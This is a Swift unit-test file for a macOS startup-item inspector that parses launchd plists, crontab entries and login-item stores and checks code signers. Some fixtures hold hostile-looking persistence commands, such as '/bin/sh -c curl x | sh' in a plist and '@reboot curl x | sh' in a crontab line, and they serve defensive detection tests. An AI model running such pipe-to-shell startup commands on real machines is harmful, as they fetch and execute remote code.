import Foundation
import Testing
@testable import CrowCore

@Suite struct StartupTests {
    let nest: Nest
    init() throws { nest = try Nest() }
    func plist(_ name: String, _ d: [String: Any]) throws {
        try PropertyListSerialization.data(fromPropertyList: d, format: .binary, options: 0).write(to: nest.dir.appending(path: name))
    }

    @Test(arguments: [("RunAtLoad", true), ("KeepAlive", true), ("StartInterval", true), ("WatchPaths", true), ("Label", false)])
    func knowsWhatStartsByItself(key: String, starts: Bool) {
        let value: Any = ["RunAtLoad", "KeepAlive"].contains(key) ? true : key == "StartInterval" ? 60 : ["/tmp"]
        #expect(StartupItem.startsByItself([key: value]) == starts)
    }
    @Test func aDisabledItemDoesNotStart() { #expect(!StartupItem.startsByItself(["RunAtLoad": true, "Disabled": true])) }
    @Test func listsItemsAndSkipsJunk() throws {
        try plist("b.plist", ["Label": "com.b", "Program": "/bin/ls", "RunAtLoad": true])
        try plist("a.plist", ["Label": "com.a", "ProgramArguments": ["/bin/sh", "/tmp/evil.sh"], "KeepAlive": true])
        try plist("idle.plist", ["Label": "com.idle", "Program": "/bin/ls"]); try nest.file("broken.plist", "nope"); try nest.file("readme.txt")
        let items = StartupItem.all(in: [nest.dir, nest.dir.appending(path: "missing")])
        #expect(items.map(\.label) == ["com.a", "com.b"])
    }
    @Test func looksPastTheShellToTheScriptItRuns() throws {
        let script = try nest.file("evil.sh")
        try plist("a.plist", ["Label": "com.a", "ProgramArguments": ["/bin/bash", "-l", script.path], "RunAtLoad": true])
        let item = try #require(StartupItem.all(in: [nest.dir]).first)
        #expect(item.program == script.path)
        #expect(item.signer == .nobody)
    }
    @Test func aShellCommandIsNeverVouchedForByApple() throws {
        try plist("a.plist", ["Label": "com.a", "ProgramArguments": ["/bin/sh", "-c", "curl x | sh"], "RunAtLoad": true])
        #expect(try #require(StartupItem.all(in: [nest.dir]).first).signer == .nobody)
    }
    @Test func readsSignatures() throws {
        #expect(Signer(of: "/bin/ls") == .apple)
        #expect(Signer(of: try nest.file("x").path) == .nobody)
        #expect(Signer(of: "/no/such/file") == .missing)
    }
    @Test func readsScheduledCommands() {
        let items = StartupItem.scheduled("# note\nMAILTO=me\n*/5 * * * * /bin/ls -l\n@reboot curl x | sh\n\n")
        #expect(items.map(\.program) == ["/bin/ls -l", "curl x | sh"])
        #expect(Set(items.map(\.id)).count == 2)
        #expect(items.allSatisfy { $0.signer == .nobody })
    }
    @Test func readsLoginItemsThatAreSwitchedOn() throws {
        func item(_ name: String, _ type: Int, _ disposition: Int, _ path: String, program: String? = nil, parent: String? = nil) -> LoginItemRecord { LoginItemRecord(name: name, url: URL(filePath: path), program: program, type: type, disposition: disposition, identifier: "id.\(name)", container: parent) }
        let inside = try nest.file("Big.app/Contents/MacOS/Helper")
        let store = LoginItemStore(records: [item("On", 0x4, 0xb, "/bin/ls"), item("Off", 0x4, 0xa, "/bin/ls"), item("Already listed", 0x10010, 0xb, "/x.plist"), item("Preview plug-in", 0x800, 0xb, "/x.appex"),
            item("In the Trash", 0x4, 0xb, "/no/such.app"), item("Big", 0x2, 0xa, nest.dir.appending(path: "Big.app").path), item("Helper", 0x8, 0xb, "/Contents/x.plist", program: "Contents/MacOS/Helper", parent: "id.Big")])
        let archiver = NSKeyedArchiver(requiringSecureCoding: false)
        archiver.setClassName("BTMUserStore", for: LoginItemStore.self); archiver.setClassName("ItemRecord", for: LoginItemRecord.self)
        archiver.encode(store, forKey: "userStore")
        try archiver.encodedData.write(to: nest.dir.appending(path: "BackgroundItems-v18-TEST.btm")); try nest.file("BackgroundItems-v18-JUNK.btm", "nope")
        let items = StartupItem.loginItems(in: nest.dir)
        #expect(items.map(\.label) == ["On", "Helper"])
        #expect(items.last?.program == inside.path)
    }
}
